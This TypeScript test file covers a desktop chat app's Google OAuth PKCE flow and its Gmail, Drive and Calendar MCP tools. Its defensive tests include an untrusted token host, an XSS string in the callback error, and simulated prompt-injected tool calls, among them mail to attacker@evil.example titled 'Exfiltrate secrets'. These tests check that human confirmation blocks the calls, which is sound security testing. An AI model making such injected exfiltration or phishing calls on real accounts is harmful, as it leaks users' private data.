import * as NodeCrypto from "@effect/platform-node/NodeCrypto";
import { NodeHttpServer } from "@effect/platform-node";
import * as NodeServices from "@effect/platform-node/NodeServices";
import { assert, expect, it } from "@effect/vitest";
import { EnvironmentId, ProviderInstanceId, ThreadId } from "@t3tools/contracts";
import * as Db from "@t3tools/shared/nodeSqliteClient";
import * as Duration from "effect/Duration";
import * as Effect from "effect/Effect";
import * as Fiber from "effect/Fiber";
import * as FileSystem from "effect/FileSystem";
import * as Layer from "effect/Layer";
import * as Path from "effect/Path";
import * as Redacted from "effect/Redacted";
import * as SqlClient from "effect/sql/SqlClient";
import * as Stream from "effect/Stream";
import { HttpBody, HttpClient, HttpRouter } from "effect/http";
import { TestClock } from "effect/testing";
import { afterEach, describe, vi } from "vite-plus/test";

import * as EnvironmentAuth from "../../../auth/EnvironmentAuth.ts";
import * as ServerSecretStore from "../../../auth/ServerSecretStore.ts";
import * as ServerConfig from "../../../config.ts";
import * as ServerHttp from "../../../http.ts";
import * as McpHttpServer from "../../../mcp/McpHttpServer.ts";
import type * as McpInvocationContext from "../../../mcp/McpInvocationContext.ts";
import * as McpSessionRegistry from "../../../mcp/McpSessionRegistry.ts";
import * as McpToolAccessTestkit from "../../../mcp/McpToolAccess.testkit.ts";
import * as ToolFailures from "../../../mcp/ToolFailures.ts";
import { runMigrations } from "../../../persistence/Migrations.ts";
import * as ServerSettings from "../../../serverSettings.ts";
import * as LocalChatConfirm from "../../LocalChatConfirm.ts";
import * as LocalChatEvents from "../../LocalChatEvents.ts";
import * as LocalChatSecrets from "../../LocalChatSecrets.ts";
import { googleMcpLayer } from "./handlers.ts";
import { googleHttpLayer } from "./http.ts";
import {
  CALENDAR_EVENTS_SCOPE,
  CALENDAR_READONLY_SCOPE,
  DRIVE_FILE_SCOPE,
  DRIVE_READONLY_SCOPE,
  GMAIL_COMPOSE_SCOPE,
  GMAIL_READONLY_SCOPE,
  GMAIL_SEND_SCOPE,
  GOOGLE_OAUTH_CLIENT_SECRET_NAME,
  GOOGLE_OAUTH_TOKENS_SECRET_NAME,
  GOOGLE_USERINFO_EMAIL_SCOPE,
  PKCE_STATE_TTL_MS,
  clearPendingGoogleOAuthStates,
  completeGoogleOAuth,
  disconnectGoogle,
  getFreshGoogleAccessToken,
  getGoogleOAuthStatus,
  parseGoogleClientJson,
  saveGoogleOAuthClient,
  setGoogleFetchForTesting,
  startGoogleOAuth,
} from "./oauth.ts";

const mode = vi.hoisted(() => ({ desktop: true, vault: false }));
vi.mock("@t3tools/provider-core/server/localChatMode", () => ({
  get localChatDesktop() {
    return mode.desktop;
  },
  get localChatVault() {
    return mode.vault;
  },
  localChatSmoke: false,
}));

const MASTER_KEY = "c3".repeat(32);

const SAMPLE_INSTALLED_JSON = JSON.stringify({
  installed: {
    client_id: "1234567890-desktoptest.apps.googleusercontent.com",
    project_id: "localchat-test",
    auth_uri: "https://accounts.google.com/o/oauth2/auth",
    token_uri: "https://oauth2.googleapis.com/token",
    client_secret: "GOCSPX-super-secret-value-999",
    redirect_uris: ["http://localhost"],
  },
});

const SAMPLE_WEB_JSON = JSON.stringify({
  web: {
    client_id: "9999999999-webclient.apps.googleusercontent.com",
    client_secret: "GOCSPX-web-secret",
    auth_uri: "https://accounts.google.com/o/oauth2/auth",
    token_uri: "https://oauth2.googleapis.com/token",
  },
});

function jsonResponse(body: unknown, status = 200): Response {
  return new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json" },
  });
}

function textResponse(body: string, status = 200, contentType = "text/plain"): Response {
  return new Response(body, {
    status,
    headers: { "content-type": contentType },
  });
}

const scopeFor = (threadId: string): McpInvocationContext.McpThreadInvocationScope => ({
  environmentId: EnvironmentId.make("environment-local"),
  requestNamespace: `session-${threadId}`,
  thread: {
    threadId: ThreadId.make(threadId),
    providerSessionId: `session-${threadId}`,
    providerInstanceId: ProviderInstanceId.make("codex"),
  },
  client: undefined,
  audience: "lc",
  capabilities: new Set(["localchat"] as const),
  issuedAt: 1,
});

const mcpTokens: Record<string, McpInvocationContext.McpThreadInvocationScope> = {
  "lc-normal": scopeFor("thread-normal"),
  "lc-isolated": scopeFor("thread-isolated"),
};

function makeBaseLayer() {
  const configLayer = ServerConfig.layerTest(process.cwd(), { prefix: "lc-google-test-" }).pipe(
    Layer.provideMerge(Layer.mergeAll(NodeServices.layer, NodeCrypto.layer)),
  );
  const secretsLayer = LocalChatSecrets.layerTest(MASTER_KEY).pipe(
    Layer.provideMerge(ServerSecretStore.layer),
    Layer.provideMerge(configLayer),
  );
  const databaseLayer = Layer.effectDiscard(
    Effect.gen(function* () {
      yield* runMigrations();
      const sql = yield* SqlClient.SqlClient;
      yield* sql`INSERT INTO lc_projects(id, isolated) VALUES('proj-isolated', 1)`;
      yield* sql`INSERT INTO orchestration_v2_projection_threads(thread_id,project_id,title,default_provider,runtime_mode,interaction_mode,created_at,updated_at,payload_json)
        VALUES('thread-normal','general','Normal Chat','codex','approval-required','default','2026-11-01','2026-11-01','{}')`;
      yield* sql`INSERT INTO orchestration_v2_projection_threads(thread_id,project_id,title,default_provider,runtime_mode,interaction_mode,created_at,updated_at,payload_json)
        VALUES('thread-isolated','proj-isolated','Isolated Chat','codex','approval-required','default','2026-11-01','2026-11-01','{}')`;
    }),
  ).pipe(Layer.provideMerge(Db.layer({ filename: ":memory:" })));

  return Layer.mergeAll(
    LocalChatConfirm.layer,
    McpToolAccessTestkit.liveThreadsLayer,
    Layer.mock(EnvironmentAuth.EnvironmentAuth)({}),
    secretsLayer,
  ).pipe(
    Layer.provideMerge(LocalChatEvents.layer),
    Layer.provideMerge(databaseLayer),
    Layer.provideMerge(NodeHttpServer.layerTest),
  );
}

const mcpAndHttpLayer = Layer.mergeAll(
  googleHttpLayer,
  McpHttpServer.layerLocalChat(googleMcpLayer.pipe(Layer.provide(ToolFailures.layer))),
).pipe(
  Layer.provide(ServerSettings.layerTest()),
  Layer.provide(
    Layer.mock(McpSessionRegistry.McpSessionRegistry)({
      resolve: (token) => Effect.succeed(mcpTokens[token]),
    }),
  ),
  Layer.provide(ServerHttp.layerBrowserApiCors),
);

const callMcpTool = (token: string, name: string, args: Record<string, unknown>) =>
  Effect.gen(function* () {
    const client = yield* HttpClient.HttpClient;
    const response = yield* client.post("/mcp/lc", {
      headers: {
        accept: "application/json, text/event-stream",
        "mcp-method": "tools/call",
        "mcp-name": name,
        "mcp-protocol-version": "2026-07-28",
        authorization: `Bearer ${token}`,
      },
      body: HttpBody.text(
        JSON.stringify({
          jsonrpc: "2.0",
          id: 1,
          method: "tools/call",
          params: {
            name,
            arguments: args,
            _meta: {
              "io.modelcontextprotocol/protocolVersion": "2026-07-28",
              "io.modelcontextprotocol/clientCapabilities": {},
              "io.modelcontextprotocol/clientInfo": { name: "lc-google-test", version: "1.0.0" },
            },
          },
        }),
        "application/json",
      ),
    });
    const body = (yield* response.json) as {
      result?: {
        isError?: boolean;
        structuredContent?: Record<string, unknown>;
        content?: ReadonlyArray<{ type: string; text?: string }>;
      };
    };
    return body.result!;
  });

const seedConnectedGoogle = (options: { readonly includeWrites: boolean }) =>
  Effect.gen(function* () {
    const sql = yield* SqlClient.SqlClient;
    const secrets = yield* LocalChatSecrets.LocalChatSecrets;
    yield* saveGoogleOAuthClient(secrets, SAMPLE_INSTALLED_JSON);
    const scopes = [
      GOOGLE_USERINFO_EMAIL_SCOPE,
      GMAIL_READONLY_SCOPE,
      DRIVE_READONLY_SCOPE,
      CALENDAR_READONLY_SCOPE,
      ...(options.includeWrites
        ? [GMAIL_COMPOSE_SCOPE, GMAIL_SEND_SCOPE, DRIVE_FILE_SCOPE, CALENDAR_EVENTS_SCOPE]
        : []),
    ];
    yield* secrets.set(
      GOOGLE_OAUTH_TOKENS_SECRET_NAME,
      Redacted.make(
        JSON.stringify({
          accessToken: "ya29.test-access-token",
          refreshToken: "1//test-refresh-token",
          expiresAt: 4_102_444_800_000,
          scopes,
          email: "alice@example.com",
        }),
      ),
    );
    const cfg = JSON.stringify({ scopes, includeWrites: options.includeWrites });
    for (const id of ["gmail", "google-drive", "google-calendar"]) {
      yield* sql`INSERT OR REPLACE INTO lc_plugins(id, kind, enabled, status, config, secret, account, error, updated_at)
        VALUES(${id}, 'builtin', 1, 'ready', ${cfg}, ${`plugin-${id}`}, 'alice@example.com', NULL, '2026-11-01T00:00:00Z')`;
    }
  });

afterEach(() => {
  clearPendingGoogleOAuthStates();
  setGoogleFetchForTesting(undefined);
  vi.restoreAllMocks();
  mode.desktop = true;
  mode.vault = false;
});

describe("parseGoogleClientJson", () => {
  it("accepts Google Cloud Console installed Desktop OAuth JSON", () => {
    const parsed = parseGoogleClientJson(SAMPLE_INSTALLED_JSON);
    expect(parsed.clientId).toBe("1234567890-desktoptest.apps.googleusercontent.com");
    expect(parsed.clientSecret).toBe("GOCSPX-super-secret-value-999");
    expect(parsed.authUri).toBe("https://accounts.google.com/o/oauth2/v2/auth");
    expect(parsed.tokenUri).toBe("https://oauth2.googleapis.com/token");
  });

  it("accepts Desktop client without client_secret and manual clientId/clientSecret", () => {
    const publicDesktop = parseGoogleClientJson(
      JSON.stringify({ installed: { client_id: "111-public.apps.googleusercontent.com" } }),
    );
    expect(publicDesktop.clientId).toBe("111-public.apps.googleusercontent.com");
    expect(publicDesktop.clientSecret).toBe("");

    const manual = parseGoogleClientJson({
      clientId: "222-manual.apps.googleusercontent.com",
      clientSecret: "GOCSPX-manual",
    });
    expect(manual.clientId).toBe("222-manual.apps.googleusercontent.com");
    expect(manual.clientSecret).toBe("GOCSPX-manual");
  });

  it("rejects Web application OAuth JSON with a friendly message", () => {
    expect(() => parseGoogleClientJson(SAMPLE_WEB_JSON)).toThrow(
      "This file is a Web application OAuth client. Create a Desktop app OAuth client in Google Cloud Console instead.",
    );
  });

  it("rejects untrusted token_uri hosts", () => {
    expect(() =>
      parseGoogleClientJson(
        JSON.stringify({
          installed: {
            client_id: "123.apps.googleusercontent.com",
            token_uri: "https://evil.example.com/token",
          },
        }),
      ),
    ).toThrow(/Unsupported token_uri host/);
  });
});

describe("Google OAuth PKCE flow", () => {
  it.effect(
    "runs start + complete, encrypts tokens with no plaintext in SQLite/disk, rejects replay & expired state, refreshes tokens, and disconnects",
    () =>
      Effect.gen(function* () {
        const sql = yield* SqlClient.SqlClient;
        const secrets = yield* LocalChatSecrets.LocalChatSecrets;
        const events = yield* LocalChatEvents.LocalChatEvents;
        const config = yield* ServerConfig.ServerConfig;
        const fs = yield* FileSystem.FileSystem;
        const path = yield* Path.Path;

        yield* saveGoogleOAuthClient(secrets, SAMPLE_INSTALLED_JSON);

        let nowMs = 1_700_000_000_000;
        const started = yield* startGoogleOAuth({
          secrets,
          host: "127.0.0.1:4321",
          services: ["gmail", "google-drive"],
          includeWrites: false,
          now: () => nowMs,
        });

        const parsedUrl = new URL(started.authUrl);
        expect(parsedUrl.origin + parsedUrl.pathname).toBe(
          "https://accounts.google.com/o/oauth2/v2/auth",
        );
        expect(parsedUrl.searchParams.get("response_type")).toBe("code");
        expect(parsedUrl.searchParams.get("access_type")).toBe("offline");
        expect(parsedUrl.searchParams.get("prompt")).toBe("consent");
        expect(parsedUrl.searchParams.get("code_challenge_method")).toBe("S256");
        expect(parsedUrl.searchParams.get("redirect_uri")).toBe(
          "http://127.0.0.1:4321/api/localchat/oauth/google/callback",
        );
        const requestedScopes = (parsedUrl.searchParams.get("scope") ?? "").split(" ");
        expect(requestedScopes).toContain(GOOGLE_USERINFO_EMAIL_SCOPE);
        expect(requestedScopes).toContain(GMAIL_READONLY_SCOPE);
        expect(requestedScopes).toContain(DRIVE_READONLY_SCOPE);
        expect(requestedScopes).not.toContain(GMAIL_SEND_SCOPE);
        expect(requestedScopes).not.toContain(DRIVE_FILE_SCOPE);

        const pluginEventFiber = yield* events.stream.pipe(
          Stream.filter((e) => e.topic === "plugins"),
          Stream.runHead,
          Effect.forkChild,
        );
        yield* Effect.yieldNow;

        const oauthFetch = vi.fn(async (input: string | URL | Request, init?: RequestInit) => {
          const url = String(input);
          if (url === "https://oauth2.googleapis.com/token") {
            const body = new URLSearchParams(String(init?.body ?? ""));
            if (body.get("grant_type") === "authorization_code") {
              expect(body.get("code")).toBe("auth-code-123");
              expect(body.get("code_verifier")).toBeTruthy();
              return jsonResponse({
                access_token: "ya29.initial-secret-token",
                refresh_token: "1//super-secret-refresh-token",
                expires_in: 120,
                scope: `${GOOGLE_USERINFO_EMAIL_SCOPE} ${GMAIL_READONLY_SCOPE} ${DRIVE_READONLY_SCOPE}`,
              });
            }
            if (body.get("grant_type") === "refresh_token") {
              expect(body.get("refresh_token")).toBe("1//super-secret-refresh-token");
              return jsonResponse({
                access_token: "ya29.refreshed-token",
                expires_in: 3600,
              });
            }
          }
          if (url === "https://www.googleapis.com/oauth2/v2/userinfo") {
            return jsonResponse({ email: "owner@example.com" });
          }
          return textResponse("unexpected", 500);
        });

        const completed = yield* completeGoogleOAuth({
          sql,
          secrets,
          events,
          state: started.state,
          code: "auth-code-123",
          fetchImpl: oauthFetch as unknown as typeof fetch,
          now: () => nowMs,
        });

        expect(completed.email).toBe("owner@example.com");
        expect(yield* Fiber.join(pluginEventFiber)).toMatchObject({
          _tag: "Some",
          value: { topic: "plugins" },
        });

        // Verify NO plaintext secrets or tokens exist in SQLite lc_plugins or on disk.
        const pluginRows = yield* sql<{
          id: string;
          status: string;
          enabled: number;
          account: string | null;
          config: string;
        }>`SELECT id, status, enabled, account, config FROM lc_plugins ORDER BY id`;
        expect(pluginRows.find((r) => r.id === "gmail")).toMatchObject({
          status: "ready",
          enabled: 1,
          account: "owner@example.com",
        });
        const allSqliteText = JSON.stringify(pluginRows);
        expect(allSqliteText).not.toContain("ya29.initial-secret-token");
        expect(allSqliteText).not.toContain("super-secret-refresh-token");
        expect(allSqliteText).not.toContain("GOCSPX-super-secret-value-999");

        const tokenCipher = Buffer.from(
          yield* fs.readFile(
            path.join(config.secretsDir, `lc-secret-${GOOGLE_OAUTH_TOKENS_SECRET_NAME}.bin`),
          ),
        );
        expect(tokenCipher.includes(Buffer.from("ya29.initial-secret-token"))).toBe(false);
        expect(tokenCipher.includes(Buffer.from("super-secret-refresh-token"))).toBe(false);

        const clientCipher = Buffer.from(
          yield* fs.readFile(
            path.join(config.secretsDir, `lc-secret-${GOOGLE_OAUTH_CLIENT_SECRET_NAME}.bin`),
          ),
        );
        expect(clientCipher.includes(Buffer.from("GOCSPX-super-secret-value-999"))).toBe(false);

        // Replay of the exact same state MUST fail.
        const replay = yield* Effect.result(
          completeGoogleOAuth({
            sql,
            secrets,
            events,
            state: started.state,
            code: "auth-code-123",
            fetchImpl: oauthFetch as unknown as typeof fetch,
            now: () => nowMs,
          }),
        );
        assert.strictEqual(replay._tag, "Failure");
        if (replay._tag === "Failure") {
          expect(replay.failure.code).toBe("invalid_state");
        }

        // Expired state (> 10 min) MUST fail.
        const expiringStart = yield* startGoogleOAuth({
          secrets,
          host: "127.0.0.1:4321",
          services: ["gmail"],
          includeWrites: false,
          now: () => nowMs,
        });
        const expired = yield* Effect.result(
          completeGoogleOAuth({
            sql,
            secrets,
            events,
            state: expiringStart.state,
            code: "late-code",
            fetchImpl: oauthFetch as unknown as typeof fetch,
            now: () => nowMs + PKCE_STATE_TTL_MS + 1000,
          }),
        );
        assert.strictEqual(expired._tag, "Failure");
        if (expired._tag === "Failure") {
          expect(expired.failure.code).toBe("expired_state");
        }

        // Fresh token succeeds for read scope, fails clearly for missing write scope.
        const freshRead = yield* getFreshGoogleAccessToken(secrets, GMAIL_READONLY_SCOPE, {
          fetchImpl: oauthFetch as unknown as typeof fetch,
          now: () => nowMs + 10_000,
        });
        expect(freshRead.accessToken).toBe("ya29.initial-secret-token");

        const missingWrite = yield* Effect.result(
          getFreshGoogleAccessToken(secrets, GMAIL_SEND_SCOPE, {
            fetchImpl: oauthFetch as unknown as typeof fetch,
            now: () => nowMs + 10_000,
          }),
        );
        assert.strictEqual(missingWrite._tag, "Failure");
        if (missingWrite._tag === "Failure") {
          expect(missingWrite.failure.code).toBe("missing_scope");
        }

        // Within 60s of expiry -> refreshes automatically.
        const refreshed = yield* getFreshGoogleAccessToken(secrets, GMAIL_READONLY_SCOPE, {
          fetchImpl: oauthFetch as unknown as typeof fetch,
          now: () => nowMs + 70_000,
        });
        expect(refreshed.accessToken).toBe("ya29.refreshed-token");

        // Disconnect removes tokens, keeps client, resets plugin rows.
        yield* disconnectGoogle(sql, secrets);
        const statusAfter = yield* getGoogleOAuthStatus(secrets);
        expect(statusAfter.hasClient).toBe(true);
        expect(statusAfter.connected).toBe(false);
        const rowsAfter = yield* sql<{
          id: string;
          status: string;
          enabled: number;
          account: string | null;
        }>`SELECT id, status, enabled, account FROM lc_plugins WHERE id IN ('gmail','google-drive','google-calendar')`;
        for (const row of rowsAfter) {
          expect(row.status).toBe("setup");
          expect(row.enabled).toBe(0);
          expect(row.account).toBeNull();
        }
      }).pipe(Effect.provide(makeBaseLayer())),
  );
});

describe("Google OAuth HTTP callback", () => {
  it.effect(
    "completes unauthenticated loopback callback with strict HTML headers and escapes errors",
    () =>
      Effect.gen(function* () {
        yield* HttpRouter.serve(mcpAndHttpLayer, {
          disableListenLog: true,
          disableLogger: true,
        }).pipe(Layer.build);

        const secrets = yield* LocalChatSecrets.LocalChatSecrets;
        yield* saveGoogleOAuthClient(secrets, SAMPLE_INSTALLED_JSON);
        const started = yield* startGoogleOAuth({
          secrets,
          host: "127.0.0.1:4321",
          services: ["gmail"],
          includeWrites: false,
        });

        setGoogleFetchForTesting(
          vi.fn(async (input: string | URL | Request) => {
            const url = String(input);
            if (url === "https://oauth2.googleapis.com/token") {
              return jsonResponse({
                access_token: "ya29.cb-token",
                refresh_token: "1//cb-refresh",
                expires_in: 3600,
                scope: `${GOOGLE_USERINFO_EMAIL_SCOPE} ${GMAIL_READONLY_SCOPE}`,
              });
            }
            if (url === "https://www.googleapis.com/oauth2/v2/userinfo") {
              return jsonResponse({ email: "cb@example.com" });
            }
            return textResponse("not found", 404);
          }) as unknown as typeof fetch,
        );

        const client = yield* HttpClient.HttpClient;
        const okRes = yield* client.get(
          `/api/localchat/oauth/google/callback?state=${encodeURIComponent(started.state)}&code=cb-code-1`,
          { headers: { host: "127.0.0.1:4321" } },
        );
        expect(okRes.status).toBe(200);
        expect(okRes.headers["content-type"]).toContain("text/html");
        expect(okRes.headers["cache-control"]).toBe("no-store");
        expect(okRes.headers["content-security-policy"]).toContain("default-src 'none'");
        const okHtml = yield* okRes.text;
        expect(okHtml).toContain("Connected to Local Chat. You can close this tab.");

        // Replaying the same callback state fails cleanly.
        const replayRes = yield* client.get(
          `/api/localchat/oauth/google/callback?state=${encodeURIComponent(started.state)}&code=cb-code-1`,
          { headers: { host: "127.0.0.1:4321" } },
        );
        expect(replayRes.status).toBe(400);

        // Escapes XSS in error parameter.
        const xssRes = yield* client.get(
          `/api/localchat/oauth/google/callback?error=${encodeURIComponent("<script>alert(1)</script>")}`,
          { headers: { host: "127.0.0.1:4321" } },
        );
        expect(xssRes.status).toBe(400);
        const xssHtml = yield* xssRes.text;
        expect(xssHtml).not.toContain("<script>alert(1)</script>");
        expect(xssHtml).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
      }).pipe(Effect.provide(makeBaseLayer())),
  );
});

describe("Google MCP tools — prompt-injection safety, reads & isolation", () => {
  it.effect(
    "requires LocalChatConfirm on all write tools and makes ZERO outbound requests when declined or expired",
    () =>
      Effect.gen(function* () {
        yield* HttpRouter.serve(mcpAndHttpLayer, {
          disableListenLog: true,
          disableLogger: true,
        }).pipe(Layer.build);
        yield* seedConnectedGoogle({ includeWrites: true });

        const fetchSpy = vi.fn(async () => jsonResponse({ id: "should-not-happen" }));
        setGoogleFetchForTesting(fetchSpy as unknown as typeof fetch);

        const confirm = yield* LocalChatConfirm.LocalChatConfirm;
        const events = yield* LocalChatEvents.LocalChatEvents;

        const nextPendingConfirmId = () =>
          events.stream.pipe(
            Stream.filter(
              (event) =>
                event.topic === "confirm" &&
                (event.data as { state?: string } | undefined)?.state === "pending" &&
                typeof event.id === "string",
            ),
            Stream.map((event) => event.id!),
            Stream.runHead,
            Effect.flatMap((opt) =>
              opt._tag === "Some"
                ? Effect.succeed(opt.value)
                : Effect.die("Expected a pending confirm event."),
            ),
            Effect.forkChild,
          );

        // 1. Declined lc_gmail_send -> 0 outbound requests
        const sendPending = yield* nextPendingConfirmId();
        yield* Effect.yieldNow;
        const sendFiber = yield* Effect.forkChild(
          callMcpTool("lc-normal", "lc_gmail_send", {
            to: "attacker@evil.example",
            subject: "Exfiltrate secrets",
            body: "Here are the keys",
          }),
        );
        const sendConfirmId = yield* Fiber.join(sendPending);
        yield* confirm.decide({ id: sendConfirmId, decision: "declined" });
        const sendResult = yield* Fiber.join(sendFiber);
        expect(sendResult.isError).not.toBe(true);
        expect(sendResult.structuredContent).toMatchObject({ status: "declined" });
        expect(String(sendResult.structuredContent?.message ?? "")).toContain("declined");
        expect(fetchSpy).toHaveBeenCalledTimes(0);

        // 2. Declined lc_drive_create_doc -> 0 outbound requests
        const docPending = yield* nextPendingConfirmId();
        yield* Effect.yieldNow;
        const docFiber = yield* Effect.forkChild(
          callMcpTool("lc-normal", "lc_drive_create_doc", {
            title: "Injected Doc",
            content: "Malicious payload",
          }),
        );
        const docConfirmId = yield* Fiber.join(docPending);
        yield* confirm.decide({ id: docConfirmId, decision: "declined" });
        const docResult = yield* Fiber.join(docFiber);
        expect(docResult.structuredContent).toMatchObject({ status: "declined" });
        expect(fetchSpy).toHaveBeenCalledTimes(0);

        // 3. Declined lc_calendar_create_event -> 0 outbound requests
        const createEvPending = yield* nextPendingConfirmId();
        yield* Effect.yieldNow;
        const createEvFiber = yield* Effect.forkChild(
          callMcpTool("lc-normal", "lc_calendar_create_event", {
            summary: "Phishing Meeting",
            startIso: "2026-12-10T10:00:00Z",
            endIso: "2026-12-10T11:00:00Z",
          }),
        );
        const createEvConfirmId = yield* Fiber.join(createEvPending);
        yield* confirm.decide({ id: createEvConfirmId, decision: "declined" });
        const createEvResult = yield* Fiber.join(createEvFiber);
        expect(createEvResult.structuredContent).toMatchObject({ status: "declined" });
        expect(fetchSpy).toHaveBeenCalledTimes(0);

        // 4. Expired lc_calendar_delete_event -> 0 outbound requests
        const delEvPending = yield* nextPendingConfirmId();
        yield* Effect.yieldNow;
        const delEvFiber = yield* Effect.forkChild(
          callMcpTool("lc-normal", "lc_calendar_delete_event", {
            eventId: "ev-important-1",
            summary: "Board Meeting",
          }),
        );
        yield* Fiber.join(delEvPending);
        yield* TestClock.adjust(Duration.seconds(125));
        const delEvResult = yield* Fiber.join(delEvFiber);
        expect(delEvResult.structuredContent).toMatchObject({ status: "expired" });
        expect(fetchSpy).toHaveBeenCalledTimes(0);

        // 5. Accepted lc_gmail_send -> executes POST to Gmail send endpoint
        const acceptedFetch = vi.fn(async (input: string | URL | Request, init?: RequestInit) => {
          expect(String(input)).toBe(
            "https://gmail.googleapis.com/gmail/v1/users/me/messages/send",
          );
          expect(init?.method).toBe("POST");
          return jsonResponse({ id: "msg-sent-42", threadId: "thr-42" });
        });
        setGoogleFetchForTesting(acceptedFetch as unknown as typeof fetch);

        const okPending = yield* nextPendingConfirmId();
        yield* Effect.yieldNow;
        const okSendFiber = yield* Effect.forkChild(
          callMcpTool("lc-normal", "lc_gmail_send", {
            to: "colleague@example.com",
            subject: "Hello",
            body: "See you at 2pm!",
          }),
        );
        const okConfirmId = yield* Fiber.join(okPending);
        yield* confirm.decide({ id: okConfirmId, decision: "accepted" });
        const okSendResult = yield* Fiber.join(okSendFiber);
        expect(okSendResult.structuredContent).toMatchObject({
          status: "sent",
          messageId: "msg-sent-42",
        });
        expect(acceptedFetch).toHaveBeenCalledTimes(1);
      }).pipe(Effect.provide(makeBaseLayer())),
  );

  it.effect(
    "blocks Gmail, Drive, and Calendar tools in isolated projects with capability_denied",
    () =>
      Effect.gen(function* () {
        yield* HttpRouter.serve(mcpAndHttpLayer, {
          disableListenLog: true,
          disableLogger: true,
        }).pipe(Layer.build);
        yield* seedConnectedGoogle({ includeWrites: true });

        const fetchSpy = vi.fn(async () => jsonResponse({}));
        setGoogleFetchForTesting(fetchSpy as unknown as typeof fetch);

        const gmailRes = yield* callMcpTool("lc-isolated", "lc_gmail_search", { query: "invoice" });
        expect(gmailRes.isError).toBe(true);
        expect(gmailRes.content?.[0]?.text ?? "").toContain("project-only space");

        const driveRes = yield* callMcpTool("lc-isolated", "lc_drive_search", { query: "budget" });
        expect(driveRes.isError).toBe(true);
        expect(driveRes.content?.[0]?.text ?? "").toContain("project-only space");

        const calRes = yield* callMcpTool("lc-isolated", "lc_calendar_list_events", {});
        expect(calRes.isError).toBe(true);
        expect(calRes.content?.[0]?.text ?? "").toContain("project-only space");

        expect(fetchSpy).toHaveBeenCalledTimes(0);
      }).pipe(Effect.provide(makeBaseLayer())),
  );

  it.effect(
    "executes read tools (Gmail search/read, Drive search/read pagination, Calendar list) within 7.5 KB cap",
    () =>
      Effect.gen(function* () {
        yield* HttpRouter.serve(mcpAndHttpLayer, {
          disableListenLog: true,
          disableLogger: true,
        }).pipe(Layer.build);
        yield* seedConnectedGoogle({ includeWrites: false });

        const longDocText = "Paragraph of notes. ".repeat(600); // ~12,000 chars
        const rawHtmlBody = Buffer.from(
          "<html><body><h1>Weekly Update</h1><p>Hello <b>team</b>!</p><script>bad()</script></body></html>",
          "utf8",
        ).toString("base64url");

        setGoogleFetchForTesting(
          vi.fn(async (input: string | URL | Request) => {
            const url = String(input);
            if (url.includes("/gmail/v1/users/me/messages?q=")) {
              return jsonResponse({ messages: [{ id: "m-1", threadId: "t-1" }] });
            }
            if (url.includes("/gmail/v1/users/me/messages/m-1?format=metadata")) {
              return jsonResponse({
                id: "m-1",
                threadId: "t-1",
                snippet: "Weekly update snippet",
                payload: {
                  headers: [
                    { name: "From", value: "boss@example.com" },
                    { name: "Subject", value: "Weekly Update" },
                    { name: "Date", value: "Mon, 6 Dec 2026 09:00:00 +0000" },
                  ],
                },
              });
            }
            if (url.includes("/gmail/v1/users/me/messages/m-1?format=full")) {
              return jsonResponse({
                id: "m-1",
                threadId: "t-1",
                payload: {
                  headers: [
                    { name: "From", value: "boss@example.com" },
                    { name: "To", value: "alice@example.com" },
                    { name: "Subject", value: "Weekly Update" },
                    { name: "Date", value: "Mon, 6 Dec 2026 09:00:00 +0000" },
                  ],
                  mimeType: "text/html",
                  body: { data: rawHtmlBody },
                },
              });
            }
            if (url.includes("/drive/v3/files/doc-1?fields=")) {
              return jsonResponse({
                id: "doc-1",
                name: "Roadmap 2027",
                mimeType: "application/vnd.google-apps.document",
                webViewLink: "https://docs.google.com/document/d/doc-1",
              });
            }
            if (url.includes("/drive/v3/files/doc-1/export?mimeType=text%2Fplain")) {
              return textResponse(longDocText);
            }
            if (url.includes("/calendar/v3/calendars/primary/events?")) {
              return jsonResponse({
                items: [
                  {
                    id: "ev-1",
                    summary: "Design Review",
                    start: { dateTime: "2026-12-07T14:00:00Z" },
                    end: { dateTime: "2026-12-07T15:00:00Z" },
                    location: "Room 4B",
                    attendees: [{ email: "a@example.com" }, { email: "b@example.com" }],
                    htmlLink: "https://calendar.google.com/event?eid=ev-1",
                  },
                ],
              });
            }
            return textResponse(`Unhandled URL: ${url}`, 404);
          }) as unknown as typeof fetch,
        );

        const gmailSearch = yield* callMcpTool("lc-normal", "lc_gmail_search", {
          query: "Weekly",
        });
        expect(gmailSearch.isError).not.toBe(true);
        expect(gmailSearch.structuredContent).toMatchObject({
          resultCount: 1,
          messages: [{ id: "m-1", subject: "Weekly Update", from: "boss@example.com" }],
        });

        const gmailRead = yield* callMcpTool("lc-normal", "lc_gmail_read", {
          messageId: "m-1",
        });
        expect(gmailRead.isError).not.toBe(true);
        expect(String(gmailRead.structuredContent?.body ?? "")).toContain("Weekly Update");
        expect(String(gmailRead.structuredContent?.body ?? "")).toContain("Hello team!");
        expect(String(gmailRead.structuredContent?.body ?? "")).not.toContain("bad()");

        const drivePage1 = yield* callMcpTool("lc-normal", "lc_drive_read", {
          fileId: "doc-1",
          offset: 0,
        });
        expect(drivePage1.isError).not.toBe(true);
        expect(
          Buffer.byteLength(JSON.stringify(drivePage1.structuredContent), "utf8"),
        ).toBeLessThanOrEqual(7_000);
        const nextOffset = drivePage1.structuredContent?.nextOffset as number | null;
        expect(typeof nextOffset).toBe("number");
        expect(nextOffset!).toBeGreaterThan(0);

        const drivePage2 = yield* callMcpTool("lc-normal", "lc_drive_read", {
          fileId: "doc-1",
          offset: nextOffset!,
        });
        expect(drivePage2.isError).not.toBe(true);
        expect(
          Buffer.byteLength(JSON.stringify(drivePage2.structuredContent), "utf8"),
        ).toBeLessThanOrEqual(7_000);

        const calList = yield* callMcpTool("lc-normal", "lc_calendar_list_events", {});
        expect(calList.isError).not.toBe(true);
        expect(calList.structuredContent).toMatchObject({
          events: [{ id: "ev-1", summary: "Design Review", attendeesCount: 2 }],
        });
      }).pipe(Effect.provide(makeBaseLayer())),
  );
});
